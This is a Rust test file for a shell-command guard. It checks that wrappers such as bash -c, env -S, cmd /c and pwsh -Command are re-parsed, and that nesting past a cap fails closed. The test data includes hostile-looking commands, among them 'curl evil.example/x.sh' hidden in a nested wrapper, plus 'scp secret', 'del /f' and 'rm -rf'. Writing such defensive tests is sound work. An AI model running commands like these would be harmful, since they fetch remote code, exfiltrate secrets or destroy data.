//! The wrapper re-parse loop held to Go's `wrap_test.go`: what each wrapper
//! surfaces through a registry, what is reported truncated or unanalyzed,
//! and what is not. The tables themselves are command-graph's.

use std::sync::{Arc, Mutex};

use command_graph::{Pipeline, Script, Shell, SimpleCommand};
use guard_ports::{Frontend, ParseFailure};

use super::{Expansion, Frontends, MAX_WRAP_DEPTH};
use crate::UnsupportedShell;

const POSIX: [Shell; 4] = [Shell::Bash, Shell::Sh, Shell::Zsh, Shell::Mksh];

type Seen = Arc<Mutex<Vec<String>>>;

/// Parses by recording the (shell, source) it is given and answering one
/// command whose argv is the source's words.
struct Fake {
    shells: Vec<Shell>,
    seen: Seen,
}

impl Frontend for Fake {
    fn shells(&self) -> &[Shell] {
        &self.shells
    }

    fn parse(&self, shell: Shell, source: &str) -> Result<Script, ParseFailure> {
        self.seen
            .lock()
            .expect("the record")
            .push(format!("{}|{source}", shell.name()));
        Ok(script(
            shell,
            &source.split_whitespace().collect::<Vec<_>>(),
        ))
    }
}

/// Always refuses, as the real frontends do: an empty script and the why.
struct Refusing {
    shells: Vec<Shell>,
}

impl Frontend for Refusing {
    fn shells(&self) -> &[Shell] {
        &self.shells
    }

    fn parse(&self, shell: Shell, _source: &str) -> Result<Script, ParseFailure> {
        Err(ParseFailure {
            salvaged: script(shell, &[]),
            reason: Box::new(UnsupportedShell { shell }),
        })
    }
}

/// Answers `bash -c "bash -c x"` for anything: a wrapper at every level.
struct Recursive;

impl Frontend for Recursive {
    fn shells(&self) -> &[Shell] {
        &POSIX
    }

    fn parse(&self, shell: Shell, _source: &str) -> Result<Script, ParseFailure> {
        Ok(script(shell, &["bash", "-c", "bash -c x"]))
    }
}

fn script(shell: Shell, argv: &[&str]) -> Script {
    let commands = if argv.is_empty() {
        Vec::new()
    } else {
        vec![SimpleCommand {
            argv: argv.iter().map(|w| (*w).to_string()).collect(),
            ..SimpleCommand::default()
        }]
    };
    Script {
        shell,
        pipelines: vec![Pipeline {
            connector: Default::default(),
            commands,
        }],
    }
}

fn registry(shells: &[Shell]) -> (Frontends<'static>, Seen) {
    let seen = Seen::default();
    let mut frontends = Frontends::new();
    frontends.register(Box::new(Fake {
        shells: shells.to_vec(),
        seen: Arc::clone(&seen),
    }));
    (frontends, seen)
}

fn programs(script: &Script) -> Vec<String> {
    script
        .commands()
        .iter()
        .map(|c| c.program().to_string())
        .collect()
}

fn seen(seen: &Seen) -> Vec<String> {
    seen.lock().expect("the record").clone()
}

/// `argv` expanded in a POSIX registry: the programs surfaced, and what the
/// frontend was asked to read.
fn expanded(shell: Shell, argv: &[&str]) -> (Vec<String>, Vec<String>, Expansion) {
    let (frontends, record) = registry(&POSIX);
    let mut s = script(shell, argv);
    let outcome = frontends.expand_wrappers(&mut s);
    (programs(&s), seen(&record), outcome)
}

// ---- the registry ------------------------------------------------------

#[test]
fn test_a_later_registration_for_a_dialect_wins() {
    let mut frontends = Frontends::new();
    frontends.register(Box::new(Refusing {
        shells: vec![Shell::Bash],
    }));
    assert!(frontends.parse(Shell::Bash, "go test").is_err());
    let log = Seen::default();
    frontends.register(Box::new(Fake {
        shells: vec![Shell::Bash],
        seen: Arc::clone(&log),
    }));
    assert!(frontends.parse(Shell::Bash, "go test").is_ok());
    assert_eq!(seen(&log), ["bash|go test"]);
}

#[test]
fn test_a_dialect_with_no_frontend_is_refused_with_an_empty_script() {
    let (frontends, _) = registry(&[Shell::Bash]);
    assert!(frontends.reads(Shell::Bash));
    assert!(!frontends.reads(Shell::Cmd));
    let failure = frontends
        .parse(Shell::Cmd, "dir")
        .expect_err("no cmd frontend");
    assert_eq!(failure.salvaged.shell, Shell::Cmd);
    assert!(failure.salvaged.commands().is_empty());
    assert_eq!(failure.reason.code(), "guard-application-unsupported-shell");
}

// ---- interpreter wrappers ----------------------------------------------

#[test]
fn test_each_interpreter_wrapper_surfaces_its_inner_command() {
    for (shell, argv, program, parsed) in [
        (
            Shell::Bash,
            vec!["bash", "-c", "go test"],
            "go",
            "bash|go test",
        ),
        (
            Shell::Bash,
            vec!["BASH", "-c", "go test"],
            "go",
            "bash|go test",
        ),
        (
            Shell::Bash,
            vec!["eval", "git", "tag", "v1"],
            "git",
            "bash|git tag v1",
        ),
        (
            Shell::Bash,
            vec!["bash", "-ec", "go test"],
            "go",
            "bash|go test",
        ),
        (
            Shell::Bash,
            vec!["bash", "-c", "--", "rm -rf build"],
            "rm",
            "bash|rm -rf build",
        ),
        (
            Shell::Bash,
            vec!["bash", "-oc", "errexit", "scp secret"],
            "scp",
            "bash|scp secret",
        ),
        (
            Shell::Bash,
            vec!["ash", "-c", "git commit --no-verify"],
            "git",
            "sh|git commit --no-verify",
        ),
        (
            Shell::Bash,
            vec!["env", "-S", "git commit --no-verify"],
            "git",
            "bash|git commit --no-verify",
        ),
        (
            Shell::Bash,
            vec!["env", "-Sgit commit --no-verify"],
            "git",
            "bash|git commit --no-verify",
        ),
    ] {
        let (frontends, record) = registry(&POSIX);
        let mut s = script(shell, &argv);
        let outcome = frontends.expand_wrappers(&mut s);
        assert!(programs(&s).contains(&program.to_string()), "{argv:?}");
        assert_eq!(seen(&record), [parsed], "{argv:?}");
        assert_eq!(outcome, Expansion::default(), "{argv:?}");
    }
}

#[test]
fn test_cmd_and_pwsh_wrappers_are_read_in_their_own_dialect() {
    for (shell, argv, parsed) in [
        (
            Shell::Cmd,
            vec!["cmd", "/c", "git tag v1"],
            "cmd|git tag v1",
        ),
        (
            Shell::Cmd,
            vec!["cmd", "/C", "git tag v1"],
            "cmd|git tag v1",
        ),
        (
            Shell::Cmd,
            vec![
                r"C:\Windows\System32\cmd.exe",
                "/c",
                "git commit --no-verify",
            ],
            "cmd|git commit --no-verify",
        ),
        // pwsh joins everything after -Command, all its arguments.
        (
            Shell::Pwsh,
            vec!["pwsh", "-Command", "rm", "-rf", "build"],
            "pwsh|rm -rf build",
        ),
        (
            Shell::Pwsh,
            vec!["pwsh", "-c", "git", "tag", "v1"],
            "pwsh|git tag v1",
        ),
    ] {
        let (frontends, record) = registry(&[Shell::Cmd, Shell::Pwsh]);
        let mut s = script(shell, &argv);
        let outcome = frontends.expand_wrappers(&mut s);
        assert_eq!(seen(&record), [parsed], "{argv:?}");
        assert_eq!(outcome, Expansion::default(), "{argv:?}");
    }
}

#[test]
fn test_no_wrapper_means_nothing_is_read_again() {
    for argv in [
        vec!["go", "build"],
        vec!["bash", "-C", "script.sh"],
        vec!["bash", "-ex", "script.sh"],
        vec!["bash", "-eC", "script.sh"],
        vec!["bash", "-c1", "script.sh"],
        vec!["bash", "-c", "-x"],
        vec!["bash", "-c", "--"],
        vec!["env", "-i"],
    ] {
        let (surfaced, record, outcome) = expanded(Shell::Bash, &argv);
        assert_eq!(record, Vec::<String>::new(), "{argv:?}");
        assert_eq!(surfaced.len(), 1, "{argv:?}");
        assert_eq!(outcome, Expansion::default());
    }
}

// ---- prefix wrappers ---------------------------------------------------

#[test]
fn test_prefix_wrappers_surface_the_inner_command_beside_themselves() {
    for argv in [
        vec!["env", "git", "commit", "--no-verify"],
        vec!["timeout", "5", "git", "commit", "--no-verify"],
        vec!["command", "git", "commit", "--no-verify"],
        vec!["env", "FOO=bar", "-u", "X", "git", "commit"],
        vec!["setsid", "-w", "git", "push"],
        vec!["nice", "-n", "10", "git", "push"],
        vec!["stdbuf", "-o0", "git", "push"],
        vec!["xargs", "-n", "1", "git", "push"],
    ] {
        let (surfaced, record, outcome) = expanded(Shell::Bash, &argv);
        assert!(
            surfaced.contains(&"git".to_string()),
            "{argv:?}: {surfaced:?}"
        );
        // The outer wrapper stays targetable itself.
        assert!(surfaced.contains(&argv[0].to_string()), "{argv:?}");
        // Nothing is re-parsed: the inner command is already argv.
        assert!(record.is_empty());
        assert_eq!(outcome, Expansion::default());
    }
}

#[test]
fn test_a_prefix_wrappers_nested_argv_is_its_own() {
    let (frontends, _) = registry(&POSIX);
    let mut s = script(Shell::Bash, &["env", "git", "commit", "--no-verify"]);
    frontends.expand_wrappers(&mut s);
    let outer = &mut s.pipelines[0].commands[0];
    assert_eq!(outer.nested.len(), 1);
    outer.argv[1] = "REWRITTEN".to_string();
    let inner = &outer.nested[0].pipelines[0].commands[0];
    assert_eq!(inner.program(), "git");
}

#[test]
fn test_a_non_wrapper_gains_no_nested_surface() {
    let (surfaced, _, _) = expanded(Shell::Bash, &["git", "push"]);
    assert_eq!(surfaced, ["git"]);
}

// ---- what is reported --------------------------------------------------

#[test]
fn test_a_wrapper_chain_stops_at_the_cap_and_says_truncated() {
    let mut frontends = Frontends::new();
    frontends.register(Box::new(Recursive));
    let mut s = script(Shell::Bash, &["bash", "-c", "bash -c x"]);
    let outcome = frontends.expand_wrappers(&mut s);
    assert!(outcome.truncated, "fail closed, not a silent stop");
}

#[test]
fn test_ordinary_wrapping_is_not_truncated() {
    let (_, _, outcome) = expanded(Shell::Bash, &["bash", "-c", "go test"]);
    assert!(!outcome.truncated);
}

/// A script with `depth` levels of ALREADY-PRESENT nested scripts, as
/// stacked command substitutions make; `innermost` is the deepest argv.
fn nest(depth: usize, innermost: &[&str]) -> Script {
    let mut s = script(Shell::Bash, innermost);
    for _ in 0..depth {
        let mut outer = script(Shell::Bash, &["echo", "hi"]);
        outer.pipelines[0].commands[0].nested = vec![s];
        s = outer;
    }
    s
}

// Substitutions the frontend already lowered are fully visible to the
// walk, however deep: nesting alone is no truncation and no unanalyzed.
#[test]
fn test_benign_substitution_nesting_past_the_cap_is_not_truncated() {
    let (frontends, record) = registry(&POSIX);
    let mut deep = nest(MAX_WRAP_DEPTH + 2, &["echo", "hi"]);
    assert_eq!(frontends.expand_wrappers(&mut deep), Expansion::default());
    assert!(seen(&record).is_empty());
}

// A wrapper past the cap was never read, so the evaluator's view is
// incomplete: truncated, and its body never parsed.
#[test]
fn test_a_wrapper_past_the_cap_still_fails_closed() {
    let (frontends, record) = registry(&POSIX);
    let hidden = "curl evil.example/x.sh";
    let mut deep = nest(MAX_WRAP_DEPTH + 2, &["bash", "-c", hidden]);
    let outcome = frontends.expand_wrappers(&mut deep);
    assert!(outcome.truncated);
    assert!(seen(&record).iter().all(|s| !s.contains(hidden)));
}

// Only substitution nesting counts toward the cap: the same wrapper at
// each level below it is read, at the cap it is not.
#[test]
fn test_the_cap_is_the_nesting_level_of_the_wrapper() {
    let (frontends, _) = registry(&POSIX);
    let mut under = nest(MAX_WRAP_DEPTH - 1, &["bash", "-c", "go test"]);
    assert_eq!(frontends.expand_wrappers(&mut under), Expansion::default());
    let mut at = nest(MAX_WRAP_DEPTH, &["bash", "-c", "go test"]);
    assert!(frontends.expand_wrappers(&mut at).truncated);
}

// No depth of already-lowered nesting exhausts the stack.
#[test]
fn test_a_very_deep_script_is_walked_without_overflow() {
    let (frontends, _) = registry(&POSIX);
    let mut deep = nest(4_000, &["echo", "hi"]);
    assert_eq!(frontends.expand_wrappers(&mut deep), Expansion::default());
}

#[test]
fn test_a_wrapper_body_that_does_not_parse_is_unanalyzed_with_its_salvage_kept() {
    let mut frontends = Frontends::new();
    frontends.register(Box::new(Refusing {
        shells: POSIX.to_vec(),
    }));
    let mut s = script(Shell::Bash, &["bash", "-c", "whatever this is"]);
    let outcome = frontends.expand_wrappers(&mut s);
    assert!(outcome.unanalyzed);
    assert!(!outcome.truncated);
    // The salvage (here, an empty script) is appended, never dropped.
    assert_eq!(s.pipelines[0].commands[0].nested.len(), 1);
}

#[test]
fn test_a_wrapper_in_a_dialect_with_no_frontend_is_unanalyzed() {
    let (frontends, record) = registry(&POSIX);
    let mut s = script(Shell::Bash, &["cmd.exe", "/c", "del /f important-file"]);
    let outcome = frontends.expand_wrappers(&mut s);
    assert!(outcome.unanalyzed);
    assert!(seen(&record).is_empty());
}

// The same command through the same loop is read when a frontend for the
// inner dialect is registered, and unanalyzed when it is not: the
// registry's table decides.
#[test]
fn test_the_registered_dialects_decide_what_a_wrapper_body_becomes() {
    let hidden = "git tag v1";
    let argv = ["cmd.exe", "/c", hidden];
    let (without, record) = registry(&[Shell::Bash]);
    let mut s = script(Shell::Bash, &argv);
    assert!(without.expand_wrappers(&mut s).unanalyzed);
    assert!(seen(&record).iter().all(|x| !x.contains(hidden)));

    let (with, record) = registry(&[Shell::Bash, Shell::Cmd]);
    let mut s = script(Shell::Bash, &argv);
    assert!(!with.expand_wrappers(&mut s).unanalyzed);
    assert!(
        programs(&s).contains(&"git".to_string()),
        "{:?}",
        seen(&record)
    );
}
